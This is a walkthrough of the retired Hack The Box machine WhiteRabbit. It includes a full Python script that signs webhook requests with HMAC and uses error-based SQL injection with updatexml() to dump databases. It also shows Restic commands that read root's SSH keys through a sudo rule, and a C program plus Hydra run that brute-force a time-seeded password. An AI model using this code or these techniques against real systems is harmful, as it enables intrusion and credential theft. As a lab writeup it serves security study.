---
title: "HTB WhiteRabbit - Writeup"
date: 2026-07-15
summary: "Uptime Kuma enumeration, signed webhook SQL injection, Restic backups, and a predictable password generator."
category: "Hack The Box"
os: "Linux"
difficulty: "Insane"
tags: ["htb", "linux", "web", "sql-injection", "hmac", "restic", "reverse-engineering", "prng"]
status: "retired"
draft: false
---

WhiteRabbit is an Insane Linux machine from Hack The Box. This one took me through quite a few different areas, from enumerating web applications and working with HMAC signatures to abusing backup permissions and reverse engineering a password generator. What made the last part interesting was that the information I needed to get root was something I had already found much earlier in the machine.

<figure>
  <img src="../../images/whiterabbit/machine-icon.png" alt="WhiteRabbit machine icon" width="300" height="300" loading="lazy" decoding="async" />
  <figcaption><em>WhiteRabbit machine icon.</em></figcaption>
</figure>

The IP I used throughout the machine was `10.129.232.22`. I added `whiterabbit.htb` to `/etc/hosts` and started enumerating.

## Attack Path

1. Discover Uptime Kuma through virtual host enumeration and find a public status page exposing additional services.
2. Find a documented n8n workflow on Wiki.js, including its webhook signing secret and a vulnerable SQL query.
3. Confirm error-based SQL injection and recover a command log containing Restic repository details and a password generation timestamp.
4. Restore a Restic snapshot, open an encrypted archive, and use Bob's SSH key to access the service on port 2222.
5. Abuse Bob's sudo permissions over Restic to read Morpheus's SSH key and access the main host.
6. Reverse engineer Neo's password generator and use the timestamp from the command log to reproduce candidate passwords.
7. Authenticate as Neo and use his unrestricted sudo permissions to obtain the root flag.

## Enumeration

I started with Nmap:

```bash
nmap 10.129.232.22 -sVC -Pn -T 5
```

```text
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.9
80/tcp    open  http    Caddy httpd
2222/tcp  open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
```

Two SSH services were running on different ports, with different package versions and host keys. I kept that in mind for later and started with the website on port 80.

<figure>
  <img src="../../images/whiterabbit/homepage.png" alt="White Rabbit pentesting services homepage" width="896" height="1052" loading="lazy" decoding="async" />
  <figcaption><em>White Rabbit pentesting services homepage.</em></figcaption>
</figure>

The site belonged to a pentesting company called White Rabbit. The news section mentioned n8n, Gophish and Uptime Kuma that gave me a few things to look out for during enumeration.

### Virtual host enumeration

```bash
gobuster vhost -u http://whiterabbit.htb/ -w subdomains-top1million-110000.txt --append-domain
```

```text
status.whiterabbit.htb Status: 302 [Size: 32] [--> /dashboard]
```

After adding `status.whiterabbit.htb` to `/etc/hosts`, I found an Uptime Kuma login page. Uptime Kuma is a self-hosted service monitoring application, so I wanted to see whether it had any publicly accessible monitoring data.

<figure>
  <img src="../../images/whiterabbit/uptime-kuma-login.png" alt="Uptime Kuma login on the status virtual host" width="2559" height="1112" loading="lazy" decoding="async" />
  <figcaption><em>Uptime Kuma login on the status virtual host.</em></figcaption>
</figure>

I started by fuzzing directories:

```bash
ffuf -u http://status.whiterabbit.htb/FUZZ -w raft-medium-words.txt
```

```text
upload       [Status: 301]
assets       [Status: 301]
screenshots  [Status: 301]
metrics      [Status: 401]
```

Nothing particularly useful came back from these results. I then looked into Uptime Kuma's usual endpoints. The ones I noted down were:

| Endpoint | Purpose |
| --- | --- |
| `/dashboard` | Authenticated dashboard |
| `/status/<slug>` | Published status page |
| `/api/status-page/<slug>` | Data behind a published status page |
| `/api/badge/<monitorID>/status` | Public status badge |
| `/api/push/:pushToken` | Token-based heartbeat endpoint |
| `/metrics` | Metrics export, depending on authentication settings |
| `/manifest.json` | Web app manifest |

Visiting `/status` gave me a blank page, so I decided to fuzz the slug rather than the application root again.

```bash
ffuf -u http://status.whiterabbit.htb/status/FUZZ -w raft-medium-words.txt
```

```text
temp [Status: 200, Size: 3359, Words: 304, Lines: 41]
```

<figure>
  <img src="../../images/whiterabbit/temporary-status.png" alt="Public temporary status page exposing other virtual hosts" width="1998" height="748" loading="lazy" decoding="async" />
  <figcaption><em>Public temporary status page exposing other virtual hosts.</em></figcaption>
</figure>

The temporary status page was much more useful than the login page. It showed the hostnames for Gophish and Wiki.js:

```text
ddb09a8558c9.whiterabbit.htb
a668910b5514e.whiterabbit.htb
```

I added both to `/etc/hosts` and moved on to the new applications.

## Wiki.js and the n8n workflow

The Wiki.js page had a ToDo note about adding authentication because sensitive information might be stored there. That made me want to look through the other pages before doing anything else.

<figure>
  <img src="../../images/whiterabbit/wiki-home.png" alt="Wiki.js homepage and ToDo note" width="2559" height="819" loading="lazy" decoding="async" />
  <figcaption><em>Wiki.js homepage and ToDo note.</em></figcaption>
</figure>

Clicking Browse under the Wiki.js logo revealed a page documenting a Gophish webhook and its n8n workflow.

<figure>
  <img src="../../images/whiterabbit/n8n-workflow.png" alt="Documented Gophish to n8n workflow" width="1904" height="979" loading="lazy" decoding="async" />
  <figcaption><em>Documented Gophish to n8n workflow.</em></figcaption>
</figure>

The documentation described how Gophish sends events to n8n, where the workflow validates the request and updates a user's phishing score in a database. It also mentioned a temporary debugging node that returns error messages. At the bottom of the page was a downloadable JSON export of the workflow.

<figure>
  <img src="../../images/whiterabbit/workflow-download.png" alt="Webhook request example and downloadable workflow JSON" width="1905" height="725" loading="lazy" decoding="async" />
  <figcaption><em>Webhook request example and downloadable workflow JSON.</em></figcaption>
</figure>

The JSON gave me two important pieces of information. The first was the HMAC configuration:

```json
{
  "parameters": {
    "action": "hmac",
    "type": "SHA256",
    "value": "={{ JSON.stringify($json.body) }}",
    "dataPropertyName": "calculated_signature",
    "secret": "<redacted>"
  }
}
```

The second was a SQL query in the MySQL node named `Get current phishing score`:

```sql
SELECT * FROM victims where email = "{{ $json.body.email }}" LIMIT 1
```

The email value was being inserted into the query directly. If I could reach this node with a modified email field, I might be able to manipulate the SQL query. The signing secret mattered because the workflow expected a valid signature before processing the request.

## Signed webhook and SQL injection

I opened the Gophish virtual host first, but it only showed a login page.

<figure>
  <img src="../../images/whiterabbit/gophish-login.png" alt="Gophish login page" width="2557" height="748" loading="lazy" decoding="async" />
  <figcaption><em>Gophish login page.</em></figcaption>
</figure>

Instead of spending time on the login, I went back to the example request from the wiki.

<figure>
  <img src="../../images/whiterabbit/webhook-request.png" alt="Example webhook request from the wiki" width="1889" height="320" loading="lazy" decoding="async" />
  <figcaption><em>Example webhook request from the wiki.</em></figcaption>
</figure>

The request was sent to the n8n virtual host `28efa8f7df.whiterabbit.htb`. I tried changing the email value in Burp Suite. The server returned an HTTP 200 response, but the response body made it clear that my request had not passed the signature check.

<figure>
  <img src="../../images/whiterabbit/invalid-signature.png" alt="Burp response rejecting the modified request signature" width="1228" height="407" loading="lazy" decoding="async" />
  <figcaption><em>Burp response rejecting the modified request signature.</em></figcaption>
</figure>

```text
Error: Provided signature is not valid
```

Changing the JSON body invalidated the original HMAC. Since I already had the secret from the workflow export, I could calculate a new signature for the modified JSON using CyberChef. The important detail was the `JSON.stringify($json.body)` expression in the workflow: the signature needed to match the compact JSON representation of the body.

<figure>
  <img src="../../images/whiterabbit/cyberchef-hmac.png" alt="CyberChef HMAC output for the modified JSON body" width="1278" height="772" loading="lazy" decoding="async" />
  <figcaption><em>CyberChef HMAC output for the modified JSON body.</em></figcaption>
</figure>

After updating the signature, I sent the modified request again. This time I got a SQL syntax error instead of the invalid-signature message.

<figure>
  <img src="../../images/whiterabbit/sql-error.png" alt="Signed request reaching the SQL query and returning a syntax error" width="1229" height="631" loading="lazy" decoding="async" />
  <figcaption><em>Signed request reaching the SQL query and returning a syntax error.</em></figcaption>
</figure>

That confirmed the modified email value was reaching the SQL query. I then tested an error-based injection using `updatexml()` and got an XPath error containing the name of a database schema.

<figure>
  <img src="../../images/whiterabbit/xpath-error.png" alt="Error-based SQL injection returning the temp schema" width="1227" height="673" loading="lazy" decoding="async" />
  <figcaption><em>Error-based SQL injection returning the temp schema.</em></figcaption>
</figure>

```text
XPATH syntax error: '~temp~'
```

The debugging node was returning database errors to the client, which meant the SQL injection could expose query results through those errors.

### Automating the extraction

Doing this manually would mean editing the JSON, calculating a new HMAC, sending the request and reading the response every time I wanted another value. I used a Python script to automate those steps.

The script built compact JSON, calculated an HMAC-SHA256 signature for each request, sent the signed request, and parsed the result between the `~` markers in the XPath error. Since the error message only returned a limited number of characters, the script extracted longer values in 30-character chunks. It enumerated schemas, tables and columns, then printed the rows from non-system schemas.

Here is the script I used, with the signing secret redacted.

```python
#!/usr/bin/env python3
import hmac
import hashlib
import json
import re
import sys
import requests

BASE_URL = "http://28efa8f7df.whiterabbit.htb/webhook/d96af3a4-21bd-4bcb-bd34-37bfc67dfd1d"
HOST_HEADER = "28efa8f7df.whiterabbit.htb"
SECRET = "<redacted>"
CHUNK_SIZE = 30
TIMEOUT = 10

session = requests.Session()
MARKER_RE = re.compile(r"XPATH syntax error: '~(.*?)~'")


def sign(body: bytes) -> str:
    return hmac.new(SECRET.encode(), body, hashlib.sha256).hexdigest()


def send(email_payload: str, message: str = "Clicked Link", campaign_id: int = 1) -> str:
    data = {"campaign_id": campaign_id, "email": email_payload, "message": message}
    body = json.dumps(data, separators=(",", ":")).encode()
    sig = sign(body)
    headers = {
        "Host": HOST_HEADER,
        "x-gophish-signature": f"sha256={sig}",
        "Content-Type": "application/json",
    }
    r = session.post(BASE_URL, headers=headers, data=body, timeout=TIMEOUT)
    return r.text


def build_payload(subquery: str) -> str:
    return f'" OR updatexml(1, concat(0x7e, ({subquery}), 0x7e), 1) ;'


def extract_raw(subquery: str):
    resp = send(build_payload(subquery))
    m = MARKER_RE.search(resp)
    return m.group(1) if m else None


def extract_full(expr: str, chunk_size: int = CHUNK_SIZE) -> str:
    result = ""
    offset = 1
    while True:
        sub = f"SELECT SUBSTRING(({expr}), {offset}, {chunk_size})"
        chunk = extract_raw(sub)
        if not chunk:
            break
        result += chunk
        if len(chunk) < chunk_size:
            break
        offset += chunk_size
    return result


def count_rows(count_query: str) -> int:
    val = extract_raw(count_query)
    try:
        return int(val)
    except (TypeError, ValueError):
        return 0


def enumerate_databases():
    dbs = []
    count = count_rows("SELECT COUNT(*) FROM information_schema.schemata")
    print(f"[*] {count} schemas found")
    for i in range(count):
        name = extract_full(f"SELECT schema_name FROM information_schema.schemata LIMIT {i},1")
        if name:
            dbs.append(name)
            print(f"    [+] {name}")
    return dbs


def enumerate_tables(db: str):
    tables = []
    count = count_rows(
        f'SELECT COUNT(*) FROM information_schema.tables WHERE table_schema="{db}"'
    )
    print(f"[*] {db}: {count} tables")
    for i in range(count):
        name = extract_full(
            f'SELECT table_name FROM information_schema.tables WHERE table_schema="{db}" LIMIT {i},1'
        )
        if name:
            tables.append(name)
            print(f"    [+] {name}")
    return tables


def enumerate_columns(db: str, table: str):
    cols = []
    count = count_rows(
        f'SELECT COUNT(*) FROM information_schema.columns '
        f'WHERE table_schema="{db}" AND table_name="{table}"'
    )
    print(f"[*] {db}.{table}: {count} columns")
    for i in range(count):
        name = extract_full(
            f'SELECT column_name FROM information_schema.columns '
            f'WHERE table_schema="{db}" AND table_name="{table}" LIMIT {i},1'
        )
        if name:
            cols.append(name)
            print(f"    [+] {name}")
    return cols


def dump_table(db: str, table: str, columns: list):
    count = count_rows(f"SELECT COUNT(*) FROM {db}.{table}")
    print(f"[*] Dumping {count} rows from {db}.{table}")
    rows = []
    for i in range(count):
        row = {}
        for col in columns:
            row[col] = extract_full(f"SELECT {col} FROM {db}.{table} LIMIT {i},1")
        rows.append(row)
        print(f"    [+] {row}")
    return rows


SKIP_SCHEMAS = {"information_schema", "mysql", "performance_schema", "sys"}


def dump_everything(dbs):
    results = {}
    for db in dbs:
        if db in SKIP_SCHEMAS:
            continue
        print(f"\n===== SCHEMA: {db} =====")
        results[db] = {}
        tables = enumerate_tables(db)
        for table in tables:
            print(f"\n--- {db}.{table} ---")
            cols = enumerate_columns(db, table)
            if not cols:
                continue
            rows = dump_table(db, table, cols)
            results[db][table] = {"columns": cols, "rows": rows}
    return results


if __name__ == "__main__":
    dbs = enumerate_databases()
    if not dbs:
        print("[!] No output extracted -- check signature/target/marker regex.")
        sys.exit(1)
    all_data = dump_everything(dbs)
    print("\n\n===== SUMMARY =====")
    print(json.dumps(all_data, indent=2))
```

```text
$ python3 sql.py
[*] 3 schemas found
    [+] information_schema
    [+] phishing
    [+] temp

===== SCHEMA: phishing =====
[*] phishing: 1 tables
    [+] victims
[*] phishing.victims: 2 columns
    [+] email
    [+] phishing_score
[*] Dumping 30 rows from phishing.victims
    <snip>

===== SCHEMA: temp =====
[*] temp: 1 tables
    [+] command_log
[*] temp.command_log: 3 columns
    [+] id
    [+] command
    [+] date
[*] Dumping 6 rows from temp.command_log
```

The `phishing.victims` table contained test email addresses and scores. The table I was interested in was `temp.command_log`.

| ID | Command | Date |
| --- | --- | --- |
| 1 | `uname -a` | 2024-08-30 10:44:01 |
| 2 | `restic init --repo rest:http://75951e6ff.whiterabbit.htb` | 2024-08-30 11:58:05 |
| 3 | `echo <redacted> > .restic_passwd` | 2024-08-30 11:58:36 |
| 4 | `rm -rf .bash_history` | 2024-08-30 11:59:02 |
| 5 | `#thatwasclose` | 2024-08-30 11:59:47 |
| 6 | `cd /home/neo/ && /opt/neo-password-generator/neo-password-generator \| passwd` | 2024-08-30 14:40:42 |

There were two leads here: a Restic repository with its password, and a custom program that had been used to generate a password for Neo. I went for the Restic repository first also kept the exact timestamp of the last command in my notes ( later on we get to know we needed that time that's why we save it later on ).

## Restic backup and Bob's SSH key

Restic is an encrypted backup tool that supports multiple storage backends, including a REST server. After adding the repository hostname to `/etc/hosts`, I tried opening it in my browser, but that didn't get me anywhere. I installed the Restic client instead.

```bash
sudo apt install restic
export RESTIC_REPOSITORY=rest:http://75951e6ff.whiterabbit.htb
export RESTIC_PASSWORD='<redacted>'
restic snapshots
```

```text
repository 5b26a938 opened (version 2, compression level auto)
ID        Time                 Host         Paths
272cacd5  2025-03-06 19:18:40  whiterabbit  /dev/shm/bob/ssh
1 snapshots
```

There was one snapshot containing Bob's SSH directory. I restored it locally:

```bash
restic restore 272cacd5 --target ~/restic_restore
```

```text
Summary: Restored 5 files/dirs (572 B) in 0:00
```

Inside the restored directory was an encrypted archive named `bob.7z`. I tried the Restic password on it first, but it wasn't the same password. I extracted the archive hash with `7z2john` and cracked it with John the Ripper.

```bash
7z2john bob.7z > bob7z.hash
```

```text
Recovered archive password: <redacted>
```

The archive contained a public and private SSH key. I used the private key to authenticate as Bob on port 2222. This got me into a system with the hostname `ebdce80611e9`, but Bob wasn't the user with the user flag.

## From Bob to Morpheus

I ran `sudo -l` to check Bob's permissions:

```text
bob@ebdce80611e9:/home$ sudo -l

User bob may run the following commands on ebdce80611e9:
    (ALL) NOPASSWD: /usr/bin/restic
```

Bob could run Restic as root without a password. That was useful because a backup program running as root can read files Bob wouldn't normally be able to access.

I initialized a local repository with a password of my choosing, backed up `/root` and listed the files in the resulting snapshot.

```bash
sudo /usr/bin/restic -r /tmp/backup init
sudo /usr/bin/restic -r /tmp/backup backup /root
sudo /usr/bin/restic -r /tmp/backup ls latest
```

```text
/root
/root/.bash_history
/root/.bashrc
/root/.cache
/root/.profile
/root/.ssh
/root/morpheus
/root/morpheus.pub
```

The two files that stood out were `morpheus` and `morpheus.pub`. Restic could display the contents directly without restoring the files to disk.

```bash
sudo /usr/bin/restic -r /tmp/backup dump latest /root/morpheus
sudo /usr/bin/restic -r /tmp/backup dump latest /root/morpheus.pub
```

```text
-----BEGIN OPENSSH PRIVATE KEY-----
<redacted>
-----END OPENSSH PRIVATE KEY-----
```

The public key comment identified `morpheus@whiterabbit.htb`. Using the recovered private key, I logged in as Morpheus on the main SSH service, port 22, and got the user flag.

## Reverse engineering Neo's password generator

Back when I dumped the command log, I found a reference to `/opt/neo-password-generator/neo-password-generator`. Now that I was on the main host, I checked that directory and found the binary was still there.

Running it twice produced two different 20-character passwords:

```text
morpheus@whiterabbit:/opt/neo-password-generator$ ./neo-password-generator
<redacted>
morpheus@whiterabbit:/opt/neo-password-generator$ ./neo-password-generator
<redacted>
```

I tried using the generated output to switch to Neo, but it didn't work.

```bash
./neo-password-generator | su neo
```

```text
Password: su: Authentication failure
```

That attempt didn't tell me much about how the program generated its passwords, so I copied the binary to my attacking machine and opened it in Ghidra.

### The main function

<figure>
  <img src="../../images/whiterabbit/ghidra-main.png" alt="Ghidra decompilation of main showing the time-derived seed" width="675" height="412" loading="lazy" decoding="async" />
  <figcaption><em>Ghidra decompilation of main showing the time-derived seed.</em></figcaption>
</figure>

The call to `gettimeofday()` stood out. The program took the current Unix timestamp in seconds, multiplied it by 1000, and added the microseconds divided by 1000. It passed that value to `generate_password()`.

In other words, the generator used the current timestamp in milliseconds as its input.

### The generate_password function

<figure>
  <img src="../../images/whiterabbit/ghidra-generator.png" alt="Ghidra decompilation of generate_password showing srand and rand" width="681" height="491" loading="lazy" decoding="async" />
  <figcaption><em>Ghidra decompilation of generate_password showing srand and rand.</em></figcaption>
</figure>

The function called `srand()` with the value passed from `main()`, then called `rand()` twenty times. Each result was reduced modulo 62 and used as an index into a string containing lowercase letters, uppercase letters and digits. Finally, the function printed the generated password using `puts()`.

This was the important part: the seed wasn't coming from a cryptographically secure random source. It came from the time the program ran.

### Why the timestamp matters

Unix time represents the number of seconds since January 1, 1970 at 00:00:00 UTC. Multiplying it by 1000 and adding the millisecond part gives a timestamp with millisecond precision.

A pseudorandom number generator is deterministic. If I initialize the same implementation with the same seed and call it in the same order, it produces the same sequence of numbers. So the 20 characters could look random while still being predictable if I knew the seed.

I didn't need to guess all 20 characters individually. I only needed to narrow down the time at which Neo's password had been generated. And I already had that from the SQL injection earlier:

```text
id: 6
command: cd /home/neo/ && /opt/neo-password-generator/neo-password-generator | passwd
date: 2024-08-30 14:40:42
```

Assuming the logged time was UTC, that corresponds to epoch second `1725028842` then we used a two-second margin on either side of that timestamp. With 1000 possible milliseconds per second, this reduced the search to 5000 candidate seeds. The same C library's `rand()` behavior was important for reproducing the generator's output.

I recreated the generator in C using the same character set and the time window from my notes:

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

void generate_password(unsigned int seed) {
    char pw[21];
    srand(seed);
    for (int i = 0; i < 20; i++) {
        int r = rand();
        pw[i] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"[r % 62];
    }
    pw[20] = '\0';
    printf("%s\n", pw);
}

int main() {
    // 2024-08-30 14:40:42 UTC
    long base_sec = 1725028842;
    for (int ms = 0; ms < 1000; ms++) {
        for (int sec_offset = -2; sec_offset <= 2; sec_offset++) {
            unsigned int seed = (base_sec + sec_offset) * 1000 + ms;
            generate_password(seed);
        }
    }
    return 0;
}
```

I compiled it and saved the generated candidates into a wordlist:

```bash
gcc gen.c -o gen
./gen > wordlist.txt
```

I tested that wordlist against Neo's SSH account in the lab.

```bash
hydra -l neo -P wordlist.txt 10.129.232.22 ssh
```

Hydra found a valid password:

```text
[DATA] max 16 tasks per 1 server, overall 16 tasks, 5000 login tries
[22][ssh] host: 10.129.232.22   login: neo   password: <redacted>
1 of 1 target successfully completed, 1 valid password found
```

It worked. The timestamp from the command log was enough to recover the password generated almost two years earlier.

## Getting root

After authenticating as Neo, I checked his sudo permissions:

```text
neo@whiterabbit:/opt/neo-password-generator$ sudo -l

User neo may run the following commands on whiterabbit:
    (ALL : ALL) ALL
```

Neo had unrestricted sudo access, so I could read the root flag and finish the machine.

## What I Took Away

- The Uptime Kuma login wasn't the interesting part of the application. Its public status page gave me access to the rest of the web attack surface.
- A leaked workflow can reveal much more than its endpoint. In this case it exposed the signing secret, the vulnerable query and the debugging behavior.
- The Restic password and the archive password were different. Recovering one credential didn't mean I could assume it would work everywhere.
- Backup permissions are worth checking carefully. Bob's sudo rule over Restic let me read files that belonged to root, without needing a root shell.
- The last command in the SQL dump turned out to be just as important as the Restic credentials. A timestamp that looked like ordinary logging information was enough to narrow down the password generator's possible outputs.

WhiteRabbit was a good example of why I keep notes on things that don't immediately lead to a shell. I found the password generation command early on, but it only became useful much later, after I had access to the binary and could see exactly how it worked.
